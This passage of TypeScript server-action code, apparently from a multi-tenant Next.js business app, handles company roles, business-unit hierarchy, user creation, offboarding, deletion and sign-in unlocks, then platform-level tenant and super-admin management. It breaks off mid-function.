  return used >= t.seat_limit ? `Seat limit reached (${used}/${t.seat_limit}). Ask the platform owner to raise your plan's seat limit.` : null;
}

function ownedId(ctx: TenantCtx, table: "roles" | "business_units" | "users" | "accounts", id: number | null): number | null {
  if (id == null) return null;
  const ok = db().prepare(`SELECT 1 FROM ${table} WHERE id = ? AND tenant_id = ?`).get(id, ctx.tenant.id);
  if (!ok) throw new Error(`Invalid ${table} reference.`);
  return id;
}

function tenantUser(ctx: TenantCtx, id: number): User {
  const u = db().prepare("SELECT * FROM users WHERE id = ? AND tenant_id = ?").get(id, ctx.tenant.id) as User | undefined;
  if (!u) throw new Error("User not found.");
  return u;
}

// ---------- Roles & Business Units ----------
export async function createLookupAction(kind: "roles" | "business_units", _: ActionResult, fd: FormData): Promise<ActionResult> {
  { const tooLong = fieldLengthError(fd, { name: TEXT_LIMITS.long }); if (tooLong) return { error: tooLong }; } // H4: no oversized text
  const ctx = await requireTenantAdmin();
  const names = str(fd, "name").split(/[\n,]/).map((s) => s.trim()).filter(Boolean);
  if (!names.length) return { error: "Enter a name." };
  if (names.some((n) => n.length > TEXT_LIMITS.name)) return { error: `Each name can be at most ${TEXT_LIMITS.name} characters.` };
  if (names.length > 100) return { error: "Add at most 100 at a time." };
  const ins = db().prepare(`INSERT OR IGNORE INTO ${kind} (tenant_id, name) VALUES (?, ?)`);
  let n = 0;
  tx(() => names.forEach((name) => { n += ins.run(ctx.tenant.id, name).changes; }));
  audit(ctx, "company", kind === "roles" ? "role.create" : "bu.create", { names });
  refresh();
  return { ok: `Added ${n} ${kind === "roles" ? "role(s)" : "business unit(s)"}.` };
}

export async function renameLookupAction(kind: "roles" | "business_units", id: number, _: ActionResult, fd: FormData): Promise<ActionResult> {
  { const tooLong = fieldLengthError(fd); if (tooLong) return { error: tooLong }; } // H4: no oversized text
  const ctx = await requireTenantAdmin();
  const name = str(fd, "name");
  if (!name) return { error: "Name required." };
  try {
    const r = db().prepare(`UPDATE ${kind} SET name = ? WHERE id = ? AND tenant_id = ?`).run(name, id, ctx.tenant.id);
    if (!r.changes) return { error: "Not found." };
  } catch {
    return { error: "That name already exists." };
  }
  audit(ctx, "company", kind === "roles" ? "role.rename" : "bu.rename", { id, name });
  refresh();
  return { ok: "Renamed." };
}

export async function deleteLookupAction(kind: "roles" | "business_units", id: number) {
  const ctx = await requireTenantAdmin();
  const row = db().prepare(`SELECT * FROM ${kind} WHERE id = ? AND tenant_id = ?`).get(id, ctx.tenant.id) as { name: string; parent_bu_id?: number | null } | undefined;
  if (!row) return;
  tx(() => {
    // child units move up one level instead of becoming orphans
    if (kind === "business_units")
      db().prepare("UPDATE business_units SET parent_bu_id = ? WHERE parent_bu_id = ? AND tenant_id = ?").run(row.parent_bu_id ?? null, id, ctx.tenant.id);
    db().prepare(`DELETE FROM ${kind} WHERE id = ? AND tenant_id = ?`).run(id, ctx.tenant.id);
  });
  audit(ctx, "company", kind === "roles" ? "role.delete" : "bu.delete", { name: row.name });
  refresh();
}

// ---------- Business Unit hierarchy ----------
const SECTOR_MAX = 60;

function buFields(ctx: TenantCtx, fd: FormData) {
  const parent = ownedId(ctx, "business_units", optId(fd, "parent_bu_id"));
  const countryRaw = str(fd, "country");
  const country = normalizeCountry(countryRaw);
  if (countryRaw && !country) throw new Error("Pick a country from the list.");
  const sector = str(fd, "industry_sector").slice(0, SECTOR_MAX) || null;
  return { parent, country, sector };
}

/** Create one or more units (comma separated) at the top level or under a parent, with optional country / sector. */
export async function createBuAction(_: ActionResult, fd: FormData): Promise<ActionResult> {
  { const tooLong = fieldLengthError(fd, { name: TEXT_LIMITS.long }); if (tooLong) return { error: tooLong }; } // H4: no oversized text
  const ctx = await requireTenantAdmin();
  const names = str(fd, "name").split(/[\n,]/).map((s) => s.trim()).filter(Boolean);
  if (!names.length) return { error: "Enter a name." };
  if (names.some((n) => n.length > TEXT_LIMITS.name)) return { error: `Each name can be at most ${TEXT_LIMITS.name} characters.` };
  if (names.length > 100) return { error: "Add at most 100 at a time." };
  let f: ReturnType<typeof buFields>;
  try { f = buFields(ctx, fd); } catch (e) { return { error: (e as Error).message }; }
  const ins = db().prepare("INSERT OR IGNORE INTO business_units (tenant_id, name, parent_bu_id, country, industry_sector) VALUES (?, ?, ?, ?, ?)");
  let n = 0;
  tx(() => names.forEach((name) => { n += ins.run(ctx.tenant.id, name, f.parent, f.country, f.sector).changes; }));
  const parentName = f.parent ? (db().prepare("SELECT name FROM business_units WHERE id = ?").get(f.parent) as { name: string }).name : null;
  audit(ctx, "company", "bu.create", { names, parent: parentName, country: f.country, industry_sector: f.sector });
  refresh();
  if (n < names.length) return { ok: `Added ${n} business unit(s); ${names.length - n} already existed (names are unique).` };
  return { ok: `Added ${n} business unit(s)${parentName ? ` under ${parentName}` : ""}.` };
}

export async function updateBuAction(id: number, _: ActionResult, fd: FormData): Promise<ActionResult> {
  { const tooLong = fieldLengthError(fd); if (tooLong) return { error: tooLong }; } // H4: no oversized text
  const ctx = await requireTenantAdmin();
  const t = ctx.tenant.id;
  const cur = db().prepare("SELECT * FROM business_units WHERE id = ? AND tenant_id = ?").get(id, t) as
    { name: string; parent_bu_id: number | null; country: string | null; industry_sector: string | null } | undefined;
  if (!cur) return { error: "Not found." };
  const name = str(fd, "name");
  if (!name) return { error: "Name required." };
  let f: ReturnType<typeof buFields>;
  try { f = buFields(ctx, fd); } catch (e) { return { error: (e as Error).message }; }
  if (f.parent === id || buWouldCycle(t, id, f.parent)) return { error: "A unit cannot sit under itself or one of its own sub-units." };
  try {
    db().prepare("UPDATE business_units SET name = ?, parent_bu_id = ?, country = ?, industry_sector = ? WHERE id = ? AND tenant_id = ?")
      .run(name, f.parent, f.country, f.sector, id, t);
  } catch {
    return { error: "That name already exists." };
  }
  const nm = (x: number | null) => (x ? (db().prepare("SELECT name FROM business_units WHERE id = ?").get(x) as { name: string } | undefined)?.name ?? `#${x}` : "—");
  const changes = Object.fromEntries(
    ([["name", cur.name, name], ["parent", nm(cur.parent_bu_id), nm(f.parent)], ["country", cur.country, f.country], ["industry_sector", cur.industry_sector, f.sector]] as const)
      .filter(([, a, b]) => (a ?? null) !== (b ?? null)).map(([k, a, b]) => [k, `${a ?? "—"} → ${b ?? "—"}`])
  );
  if (Object.keys(changes).length) audit(ctx, "company", "bu.update", { unit: name, changes });
  refresh();
  return { ok: "Saved." };
}

// ---------- Users ----------
function wouldCycle(ctx: TenantCtx, userId: number, managerId: number | null) {
  if (managerId == null) return false;
  return subtreeUserIds(ctx.tenant.id, userId).includes(managerId);
}

export async function createUserAction(_: ActionResult, fd: FormData): Promise<ActionResult> {
  { const tooLong = fieldLengthError(fd); if (tooLong) return { error: tooLong }; } // H4: no oversized text
  const ctx = await requireTenantAdmin();
  const name = str(fd, "name");
  const email = str(fd, "email").toLowerCase();
  let pw = str(fd, "password");
  if (!name || !EMAIL_RE.test(email)) return { error: "Name and a valid email are required." };
  if (db().prepare("SELECT 1 FROM users WHERE email = ?").get(email)) return { error: "That email is already in use." };
  const seat = seatCheck(ctx.tenant);
  if (seat) return { error: seat };
  if (pw && passwordPolicyError(pw)) return { error: PASSWORD_POLICY_MESSAGE };
  const generated = !pw;
  if (!pw) pw = tempPassword();
  try {
    const roleId = ownedId(ctx, "roles", optId(fd, "role_id"));
    const buId = ownedId(ctx, "business_units", optId(fd, "bu_id"));
    const mgr = ownedId(ctx, "users", optId(fd, "reports_to"));
    const isAdmin = fd.get("is_company_admin") === "on" ? 1 : 0;
    const country = normalizeCountry(str(fd, "country"));
    if (str(fd, "country") && !country) throw new Error("Pick a country from the list.");
    const designation = str(fd, "designation").slice(0, 100) || null;
    db().prepare("INSERT INTO users (tenant_id, email, name, password_hash, is_company_admin, role_id, bu_id, reports_to, country, designation, must_change_password) VALUES (?,?,?,?,?,?,?,?,?,?,1)")
      .run(ctx.tenant.id, email, name, hashPassword(pw), isAdmin, roleId, buId, mgr, country, designation);
  } catch (e) {
    return { error: (e as Error).message };
  }
  audit(ctx, "company", "user.create", { email, name });
  refresh();
  return { ok: `User created: ${email}${generated ? ` / temporary password: ${pw}` : ""}. They will choose their own password at first sign-in.` };
}

export async function updateUserAction(userId: number, _: ActionResult, fd: FormData): Promise<ActionResult> {
  { const tooLong = fieldLengthError(fd); if (tooLong) return { error: tooLong }; } // H4: no oversized text
  const ctx = await requireTenantAdmin();
  try {
    const u = tenantUser(ctx, userId);
    const name = str(fd, "name") || u.name;
    const email = (str(fd, "email") || u.email).toLowerCase();
    if (!EMAIL_RE.test(email)) return { error: "Invalid email." };
    if (db().prepare("SELECT 1 FROM users WHERE email = ? AND id != ?").get(email, userId)) return { error: "Email already in use." };
    const roleId = ownedId(ctx, "roles", optId(fd, "role_id"));
    const buId = ownedId(ctx, "business_units", optId(fd, "bu_id"));
    const mgr = ownedId(ctx, "users", optId(fd, "reports_to"));
    if (mgr === userId || wouldCycle(ctx, userId, mgr)) return { error: "Reports To would create a loop in the hierarchy." };
    let isAdmin = fd.get("is_company_admin") === "on" ? 1 : 0;
    if (!ctx.impersonating && userId === ctx.user.id && !isAdmin) {
      isAdmin = 1; // admins cannot lock themselves out
    }
    // country / designation are only touched when the form carries them
    const country = fd.has("country") ? normalizeCountry(str(fd, "country")) : u.country;
    if (fd.has("country") && str(fd, "country") && !country) return { error: "Pick a country from the list." };
    const designation = fd.has("designation") ? str(fd, "designation").slice(0, 100) || null : u.designation;
    db().prepare("UPDATE users SET name = ?, email = ?, role_id = ?, bu_id = ?, reports_to = ?, is_company_admin = ?, country = ?, designation = ? WHERE id = ? AND tenant_id = ?")
      .run(name, email, roleId, buId, mgr, isAdmin, country, designation, userId, ctx.tenant.id);
    audit(ctx, "company", "user.update", {
      email,
      changes: Object.fromEntries(
        ([["name", u.name, name], ["email", u.email, email], ["role_id", u.role_id, roleId], ["bu_id", u.bu_id, buId], ["reports_to", u.reports_to, mgr], ["is_company_admin", u.is_company_admin, isAdmin], ["country", u.country, country], ["designation", u.designation, designation]] as const)
          .filter(([, a, b]) => a !== b).map(([k, a, b]) => [k, `${a ?? "—"} → ${b ?? "—"}`])
      ),
    });
  } catch (e) {
    return { error: (e as Error).message };
  }
  refresh();
  return { ok: "Saved." };
}

export async function setUserGrantsAction(userId: number, _: ActionResult, fd: FormData): Promise<ActionResult> {
  { const tooLong = fieldLengthError(fd); if (tooLong) return { error: tooLong }; } // H4: no oversized text
  const ctx = await requireTenantAdmin();
  const u = tenantUser(ctx, userId);
  const buIds = fd.getAll("bu_ids").map(Number).filter((id) => ownedId(ctx, "business_units", id));
  const accIds = fd.getAll("account_ids").map(Number).filter((id) => ownedId(ctx, "accounts", id));
  tx(() => {
    db().prepare("DELETE FROM user_bu_grants WHERE user_id = ? AND tenant_id = ?").run(userId, ctx.tenant.id);
    db().prepare("DELETE FROM user_account_grants WHERE user_id = ? AND tenant_id = ?").run(userId, ctx.tenant.id);
    const b = db().prepare("INSERT INTO user_bu_grants (tenant_id, user_id, bu_id) VALUES (?,?,?)");
    const a = db().prepare("INSERT INTO user_account_grants (tenant_id, user_id, account_id) VALUES (?,?,?)");
    buIds.forEach((id) => b.run(ctx.tenant.id, userId, id));
    accIds.forEach((id) => a.run(ctx.tenant.id, userId, id));
  });
  const buNames = buIds.length ? (db().prepare(`SELECT group_concat(name, ', ') n FROM business_units WHERE id IN (${buIds.map(() => "?").join(",")})`).get(...buIds) as { n: string }).n : "none";
  const accNames = accIds.length ? (db().prepare(`SELECT group_concat(name, ', ') n FROM accounts WHERE id IN (${accIds.map(() => "?").join(",")})`).get(...accIds) as { n: string }).n : "none";
  audit(ctx, "company", "user.access_grants.set", { email: u.email, business_units: buNames, accounts: accNames });
  refresh();
  return { ok: `Additional access saved: ${buIds.length} business unit(s), ${accIds.length} account(s).` };
}

export async function setUserStatusAction(userId: number, status: "active" | "disabled", _: ActionResult): Promise<ActionResult> {
  const ctx = await requireTenantAdmin();
  const u = tenantUser(ctx, userId);
  if (status === "disabled" && userId === ctx.user.id) return { error: "You cannot disable yourself." };
  if (status === "active" && u.status !== "active") {
    const seat = seatCheck(ctx.tenant);
    if (seat) return { error: seat };
  }
  db().prepare("UPDATE users SET status = ? WHERE id = ?").run(status, userId);
  if (status === "disabled") db().prepare("DELETE FROM sessions WHERE user_id = ?").run(userId);
  audit(ctx, "company", status === "active" ? "user.enable" : "user.disable", { email: u.email });
  refresh();
  return { ok: status === "active" ? "User enabled." : "User disabled." };
}

export async function resetUserPasswordAction(userId: number, _: ActionResult): Promise<ActionResult> {
  const ctx = await requireTenantAdmin();
  const u = tenantUser(ctx, userId);
  const pw = tempPassword();
  db().prepare("UPDATE users SET password_hash = ?, must_change_password = 1 WHERE id = ?").run(hashPassword(pw), userId);
  db().prepare("DELETE FROM sessions WHERE user_id = ?").run(userId);
  const unlocked = clearSignInLock(u.email);
  audit(ctx, "company", "user.reset_password", { email: u.email, sign_in_lock_lifted: unlocked });
  return { ok: `Temporary password for ${u.email} (they must change it at sign-in): ${pw}${unlocked ? ". Their sign-in lock is lifted: they can sign in now." : ""}` };
}

/** One-click offboarding: move book of business + direct reports (+ optionally access grants) to a successor, then disable. */
export async function offboardUserAction(userId: number, _: ActionResult, fd: FormData): Promise<ActionResult> {
  { const tooLong = fieldLengthError(fd); if (tooLong) return { error: tooLong }; } // H4: no oversized text
  const ctx = await requireTenantAdmin();
  const u = tenantUser(ctx, userId);
  const toId = Number(fd.get("to_user_id"));
  const disable = fd.get("disable") === "on";
  const moveGrants = fd.get("move_grants") === "on";
  if (!toId || toId === userId) return { error: "Choose a different user to receive the book." };
  if (userId === ctx.user.id && disable) return { error: "You cannot disable yourself." };
  const to = tenantUser(ctx, toId);
  if (to.status !== "active") return { error: "The receiving user must be active." };

  const result = tx(() => {
    const accounts = db().prepare("UPDATE accounts SET owner_id = ?, updated_at = datetime('now') WHERE owner_id = ? AND tenant_id = ?").run(toId, userId, ctx.tenant.id).changes;
    // successor inherits the leaver's manager if they were a direct report (prevents a self-loop)
    if (to.reports_to === userId) db().prepare("UPDATE users SET reports_to = ? WHERE id = ?").run(u.reports_to, toId);
    const reports = db().prepare("UPDATE users SET reports_to = ? WHERE reports_to = ? AND tenant_id = ? AND id != ?").run(toId, userId, ctx.tenant.id, toId).changes;
    let grants = 0;
    if (moveGrants) {
      grants += db().prepare("INSERT OR IGNORE INTO user_bu_grants (tenant_id, user_id, bu_id) SELECT tenant_id, ?, bu_id FROM user_bu_grants WHERE user_id = ?").run(toId, userId).changes;
      grants += db().prepare("INSERT OR IGNORE INTO user_account_grants (tenant_id, user_id, account_id) SELECT tenant_id, ?, account_id FROM user_account_grants WHERE user_id = ?").run(toId, userId).changes;
      db().prepare("DELETE FROM user_bu_grants WHERE user_id = ?").run(userId);
      db().prepare("DELETE FROM user_account_grants WHERE user_id = ?").run(userId);
    }
    if (disable) {
      db().prepare("UPDATE users SET status = 'disabled' WHERE id = ?").run(userId);
      db().prepare("DELETE FROM sessions WHERE user_id = ?").run(userId);
    }
    return { accounts, reports, grants };
  });
  audit(ctx, "company", "user.offboard_transfer", {
    from: u.email, to: to.email, accounts_moved: result.accounts, direct_reports_moved: result.reports,
    grants_moved: result.grants, disabled: disable,
  });
  refresh();
  return { ok: `Transferred ${result.accounts} account(s) and ${result.reports} direct report(s) to ${to.name}${disable ? `; ${u.name} disabled` : ""}.` };
}

/**
 * OBS-0008: delete a user. Only once nobody depends on them: their accounts and direct reports must
 * have been transferred first (transfer is a separate step and never deletes). A reason is required.
 * A verified backup is taken first; then the person and their sign-in email leave the database:
 * the audit log keeps their name ("deleted user") but not their email.
 */
export async function deleteUserAction(userId: number, _: ActionResult, fd: FormData): Promise<ActionResult> {
  { const tooLong = fieldLengthError(fd); if (tooLong) return { error: tooLong }; } // H4: no oversized text
  const ctx = await requireTenantAdmin();
  let u: User;
  try { u = tenantUser(ctx, userId); } catch (e) { return { error: (e as Error).message }; }
  if (userId === ctx.user.id) return { error: "You cannot delete yourself." };
  const reason = String(fd.get("reason") ?? "");
  const note = String(fd.get("reason_other") ?? "").trim();
  if (!(USER_DELETE_REASONS as readonly string[]).includes(reason)) return { error: "Choose a reason for deleting this user." };
  if (reason === "Other" && !note) return { error: "Describe the reason when you choose Other." };
  const t = ctx.tenant.id;
  const owned = (db().prepare("SELECT COUNT(*) n FROM accounts WHERE owner_id = ? AND tenant_id = ?").get(userId, t) as { n: number }).n;
  const reports = (db().prepare("SELECT COUNT(*) n FROM users WHERE reports_to = ? AND tenant_id = ?").get(userId, t) as { n: number }).n;
  if (owned || reports) {
    return { error: `Transfer ${u.name}'s ${owned} account(s) and ${reports} direct report(s) to someone first (Transfer section above), then delete.` };
  }
  if (u.is_company_admin) {
    const others = (db().prepare("SELECT COUNT(*) n FROM users WHERE tenant_id = ? AND is_company_admin = 1 AND status = 'active' AND id != ?").get(t, userId) as { n: number }).n;
    if (!others) return { error: "This is the only active Company Admin. Make someone else a Company Admin first." };
  }
  if (String(fd.get("confirm") ?? "").trim().toLowerCase() !== u.email.toLowerCase()) {
    return { error: `Type ${u.email} to confirm.` };
  }

  const b = backupBeforeDeletion(`user-${userId}`);
  if (!b.ok) return { error: b.error };
  const label = `deleted user (${u.name})`;
  tx(() => {
    db().prepare("DELETE FROM users WHERE id = ? AND tenant_id = ?").run(userId, t); // sessions and grants cascade
    // the email leaves the database: scrub it from the audit trail, keep the name so history still reads
    db().prepare("UPDATE audit_log SET actor_email = ? WHERE actor_id = ? AND tenant_id IS ?").run(label, userId, t);
    db().prepare("UPDATE audit_log SET details = REPLACE(details, ?, ?) WHERE tenant_id = ? AND instr(lower(details), lower(?)) > 0")
      .run(u.email, label, t, u.email);
  });
  removeUserUploads([userId]);
  audit(ctx, "company", "user.delete", { user: u.name, reason, ...(note ? { note } : {}), backup: b.folder });
  refresh();
  redirect(`/w/admin/users?deleted=${encodeURIComponent(u.name)}`);
}

/** OBS-0413: a Company Admin lifts a user's 15-minute sign-in lock. */
export async function unlockUserAction(userId: number, _: ActionResult): Promise<ActionResult> {
  const ctx = await requireTenantAdmin();
  let u: User;
  try { u = tenantUser(ctx, userId); } catch (e) { return { error: (e as Error).message }; }
  const lifted = clearSignInLock(u.email);
  if (lifted) audit(ctx, "company", "user.unlock", { email: u.email });
  refresh();
  return { ok: lifted ? `${u.name} can sign in again.` : `${u.name} was not locked.` };
}
```

### app/actions/platform.ts

235 lines

```ts
"use server";
import { redirect } from "next/navigation";
import { revalidatePath } from "next/cache";
import { db, tx } from "@/lib/db";
import { hashPassword, requireSuper, setImpersonation, tempPassword } from "@/lib/auth";
import { fieldLengthError } from "@/lib/text-input";
import { audit } from "@/lib/audit";
import { PASSWORD_POLICY_MESSAGE, passwordPolicyError } from "@/lib/password-policy";
import { applyStarterConfig } from "@/lib/tenant-setup";
import { purgeTenant } from "@/lib/retention";
import { planSeatError } from "@/lib/plans";
import { clearSignInLock } from "@/lib/login-guard";
import type { ActionResult, Tenant, User } from "@/lib/types";

const str = (fd: FormData, k: string) => String(fd.get(k) ?? "").trim();
/** Seat limit: a whole number from 1 to 100,000 (returns an error message otherwise). */
const seatLimit = (v: string): number | string => (/^\d{1,6}$/.test(v) && +v >= 1 && +v <= 100000 ? +v : "Seat limit must be a whole number from 1 to 100,000.");
const EMAIL_RE = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
/** OBS-0009: retention days: blank = keep until deleted by hand, else a whole number from 1 to 3650. */
const retentionDays = (v: string): number | null | string =>
  v === "" ? null : /^\d{1,4}$/.test(v) && +v >= 1 && +v <= 3650 ? +v : "Delete-after days must be a whole number from 1 to 3,650 (or blank to keep).";

function slugify(s: string) {
  return s.toLowerCase().replace(/[^a-z0-9]+/g, "-").replace(/^-|-$/g, "").slice(0, 40) || "company";
}

function activeSeats(tenantId: number) {
  return (db().prepare("SELECT COUNT(*) c FROM users WHERE tenant_id = ? AND status = 'active'").get(tenantId) as { c: number }).c;
}

export async function createTenantAction(_: ActionResult, fd: FormData): Promise<ActionResult> {
  { const tooLong = fieldLengthError(fd); if (tooLong) return { error: tooLong }; } // H4: no oversized text
  const ctx = await requireSuper();
  const name = str(fd, "name");
  const plan = str(fd, "plan_tier") || "Starter";
  const seats = seatLimit(str(fd, "seat_limit") || "1");
  if (typeof seats === "string") return { error: seats };
  { const e = planSeatError(plan, seats); if (e) return { error: e }; }
  const retention = retentionDays(str(fd, "retention_days"));
  if (typeof retention === "string") return { error: retention };
  const adminName = str(fd, "admin_name");
  const adminEmail = str(fd, "admin_email").toLowerCase();
  let pw = str(fd, "admin_password");
  if (!name) return { error: "Company name is required." };
  if (!adminName || !EMAIL_RE.test(adminEmail)) return { error: "A valid Company Admin name and email are required." };
  if (db().prepare("SELECT 1 FROM users WHERE email = ?").get(adminEmail)) return { error: "That email is already in use." };
  if (pw && passwordPolicyError(pw)) return { error: PASSWORD_POLICY_MESSAGE };
  const generated = !pw;
  if (!pw) pw = tempPassword();
  let slug = slugify(name);
  let i = 2;
  while (db().prepare("SELECT 1 FROM tenants WHERE slug = ?").get(slug)) slug = `${slugify(name)}-${i++}`;
  const tenantId = tx(() => {
    const t = db().prepare("INSERT INTO tenants (name, slug, plan_tier, seat_limit, retention_days) VALUES (?, ?, ?, ?, ?)").run(name, slug, plan, seats, retention);
    const id = Number(t.lastInsertRowid);
    applyStarterConfig(id);
    db().prepare("INSERT INTO users (tenant_id, email, name, password_hash, is_company_admin, must_change_password) VALUES (?, ?, ?, ?, 1, 1)")
      .run(id, adminEmail, adminName, hashPassword(pw));
    return id;
  });
  audit(ctx, "platform", "tenant.create", { name, plan, seats, retention_days: retention, admin: adminEmail }, { tenantId });
  revalidatePath("/platform");
  return { ok: `Created ${name}. Company Admin: ${adminEmail}${generated ? ` / temporary password: ${pw}` : ""}` };
}

export async function updateTenantAction(tenantId: number, _: ActionResult, fd: FormData): Promise<ActionResult> {
  { const tooLong = fieldLengthError(fd); if (tooLong) return { error: tooLong }; } // H4: no oversized text
  const ctx = await requireSuper();
  const t = db().prepare("SELECT * FROM tenants WHERE id = ?").get(tenantId) as Tenant | undefined;
  if (!t) return { error: "Company not found." };
  const name = str(fd, "name") || t.name;
  const plan = str(fd, "plan_tier") || t.plan_tier;
  const seats = str(fd, "seat_limit") ? seatLimit(str(fd, "seat_limit")) : t.seat_limit;
  if (typeof seats === "string") return { error: seats };
  // OBS-0007: seats must fit the tier (checked when either changes, so an old company can still be renamed)
  if (plan !== t.plan_tier || seats !== t.seat_limit) { const e = planSeatError(plan, seats); if (e) return { error: e }; }
  const retention = fd.has("retention_days") ? retentionDays(str(fd, "retention_days")) : t.retention_days;
  if (typeof retention === "string") return { error: retention };
  db().prepare("UPDATE tenants SET name = ?, plan_tier = ?, seat_limit = ?, retention_days = ? WHERE id = ?").run(name, plan, seats, retention, tenantId);
  audit(ctx, "platform", "tenant.update", {
    from: { name: t.name, plan: t.plan_tier, seats: t.seat_limit, retention_days: t.retention_days },
    to: { name, plan, seats, retention_days: retention },
  }, { tenantId });
  revalidatePath("/platform", "layout");
  // a downgrade is allowed even below the seats in use (downsizing); say what it means
  const used = activeSeats(tenantId);
  if (used > seats) return { ok: `Saved. ${used} users are active but the limit is now ${seats}: no one new can be added or re-enabled until enough are disabled or deleted.` };
  return { ok: "Saved." };
}

export async function setTenantStatusAction(tenantId: number, status: "active" | "suspended") {
  const ctx = await requireSuper();
  // OBS-0009: the retention clock starts at suspension and stops on reactivation
  db().prepare("UPDATE tenants SET status = ?, suspended_at = CASE WHEN ? = 'suspended' THEN COALESCE(suspended_at, datetime('now')) ELSE NULL END WHERE id = ?")
    .run(status, status, tenantId);
  if (status === "suspended") {
    // kill live sessions of that tenant's users
    db().prepare("DELETE FROM sessions WHERE user_id IN (SELECT id FROM users WHERE tenant_id = ?)").run(tenantId);
  }
  audit(ctx, "platform", status === "active" ? "tenant.activate" : "tenant.suspend", "", { tenantId });
  revalidatePath("/platform", "layout");
}

export async function createCompanyAdminAction(tenantId: number, _: ActionResult, fd: FormData): Promise<ActionResult> {
  { const tooLong = fieldLengthError(fd); if (tooLong) return { error: tooLong }; } // H4: no oversized text
  const ctx = await requireSuper();
  const name = str(fd, "name");
  const email = str(fd, "email").toLowerCase();
  if (!name || !EMAIL_RE.test(email)) return { error: "Name and a valid email are required." };
  if (db().prepare("SELECT 1 FROM users WHERE email = ?").get(email)) return { error: "That email is already in use." };
  const t = db().prepare("SELECT * FROM tenants WHERE id = ?").get(tenantId) as Tenant;
  if (activeSeats(tenantId) >= t.seat_limit) return { error: `Seat limit reached (${t.seat_limit}). Raise the limit first.` };
  const pw = tempPassword();
  db().prepare("INSERT INTO users (tenant_id, email, name, password_hash, is_company_admin, must_change_password) VALUES (?, ?, ?, ?, 1, 1)").run(tenantId, email, name, hashPassword(pw));
  audit(ctx, "platform", "company_admin.create", { email }, { tenantId });
  revalidatePath(`/platform/tenants/${tenantId}`);
  return { ok: `Company Admin created: ${email} / temporary password: ${pw}` };
}

function tenantUser(tenantId: number, userId: number) {
  const u = db().prepare("SELECT * FROM users WHERE id = ? AND tenant_id = ?").get(userId, tenantId) as User | undefined;
  if (!u) throw new Error("User not found in this company.");
  return u;
}

export async function setCompanyAdminFlagAction(tenantId: number, _: ActionResult, fd: FormData): Promise<ActionResult> {
  { const tooLong = fieldLengthError(fd); if (tooLong) return { error: tooLong }; } // H4: no oversized text
  const ctx = await requireSuper();
  const userId = Number(fd.get("user_id"));
  const on = fd.get("on") === "1";
  const u = tenantUser(tenantId, userId);
  db().prepare("UPDATE users SET is_company_admin = ? WHERE id = ?").run(on ? 1 : 0, userId);
  audit(ctx, "platform", on ? "company_admin.assign" : "company_admin.revoke", { email: u.email }, { tenantId });
  revalidatePath(`/platform/tenants/${tenantId}`);
  return { ok: `${u.email} ${on ? "is now a Company Admin" : "is no longer a Company Admin"}.` };
}

export async function platformSetUserStatusAction(tenantId: number, userId: number, status: "active" | "disabled", _: ActionResult): Promise<ActionResult> {
  const ctx = await requireSuper();
  const u = tenantUser(tenantId, userId);
  if (status === "active") {
    const t = db().prepare("SELECT * FROM tenants WHERE id = ?").get(tenantId) as Tenant;
    if (u.status !== "active" && activeSeats(tenantId) >= t.seat_limit) return { error: `Seat limit reached (${t.seat_limit}).` };
  } else {
    db().prepare("DELETE FROM sessions WHERE user_id = ?").run(userId);
  }
  db().prepare("UPDATE users SET status = ? WHERE id = ?").run(status, userId);
  audit(ctx, "platform", status === "active" ? "user.enable" : "user.disable", { email: u.email }, { tenantId });
  revalidatePath(`/platform/tenants/${tenantId}`);
  return { ok: `${u.email} ${status === "active" ? "enabled" : "disabled"}.` };
}

/** OBS-0007: the Super Admin corrects a Company Admin's name or sign-in email. */
export async function platformUpdateUserAction(tenantId: number, userId: number, _: ActionResult, fd: FormData): Promise<ActionResult> {
  { const tooLong = fieldLengthError(fd); if (tooLong) return { error: tooLong }; } // H4: no oversized text
  const ctx = await requireSuper();
  let u: User;
  try { u = tenantUser(tenantId, userId); } catch (e) { return { error: (e as Error).message }; }
  const name = str(fd, "name");
  const email = str(fd, "email").toLowerCase();
  if (!name || !EMAIL_RE.test(email)) return { error: "Name and a valid email are required." };
  if (name === u.name && email === u.email.toLowerCase()) return { ok: "Nothing changed." };
  if (email !== u.email.toLowerCase() && db().prepare("SELECT 1 FROM users WHERE email = ? AND id != ?").get(email, userId)) {
    return { error: "That email is already used by another user." };
  }
  db().prepare("UPDATE users SET name = ?, email = ? WHERE id = ?").run(name, email, userId);
  // a new sign-in email: end the old sessions so the person signs in again with the new one
  if (email !== u.email.toLowerCase()) db().prepare("DELETE FROM sessions WHERE user_id = ?").run(userId);
  audit(ctx, "platform", "company_admin.update", { from: { name: u.name, email: u.email }, to: { name, email } }, { tenantId });
  revalidatePath(`/platform/tenants/${tenantId}`);
  return { ok: email !== u.email.toLowerCase() ? `Saved. ${name} now signs in with ${email}.` : "Saved." };
}

export async function platformResetPasswordAction(tenantId: number, userId: number, _: ActionResult): Promise<ActionResult> {
  const ctx = await requireSuper();
  const u = tenantUser(tenantId, userId);
  const pw = tempPassword();
  db().prepare("UPDATE users SET password_hash = ?, must_change_password = 1 WHERE id = ?").run(hashPassword(pw), userId);
  db().prepare("DELETE FROM sessions WHERE user_id = ?").run(userId);
  const unlocked = clearSignInLock(u.email);
  audit(ctx, "platform", "company_admin.reset_password", { email: u.email, sign_in_lock_lifted: unlocked }, { tenantId });
  return { ok: `Temporary password for ${u.email}: ${pw}${unlocked ? " (their sign-in lock is lifted: they can sign in now)" : ""}` };
}

export async function inspectTenantAction(tenantId: number) {
  const ctx = await requireSuper();
  const t = db().prepare("SELECT * FROM tenants WHERE id = ?").get(tenantId) as Tenant | undefined;
  if (!t) return;
  setImpersonation(ctx.token, tenantId);
  audit(ctx, "platform", "tenant.inspect.start", `Inspecting workspace of ${t.name}`, { tenantId });
  redirect("/w");
}

export async function updatePlatformSettingsAction(_: ActionResult, fd: FormData): Promise<ActionResult> {
  { const tooLong = fieldLengthError(fd); if (tooLong) return { error: tooLong }; } // H4: no oversized text
  const ctx = await requireSuper();
  const brand = str(fd, "brand_name");
  const domain = str(fd, "brand_domain").toLowerCase();
  const email = str(fd, "email").toLowerCase();
  const name = str(fd, "name");
  if (!brand || !domain) return { error: "Brand name and domain are required." };
  if (!EMAIL_RE.test(email)) return { error: "Super Admin email is invalid." };
  const clash = db().prepare("SELECT 1 FROM users WHERE email = ? AND id != ?").get(email, ctx.user.id);
  if (clash) return { error: "That email belongs to another user." };
  const before = db().prepare("SELECT brand_name, brand_domain FROM platform_settings WHERE id = 1").get();
  db().prepare("UPDATE platform_settings SET brand_name = ?, brand_domain = ? WHERE id = 1").run(brand, domain);
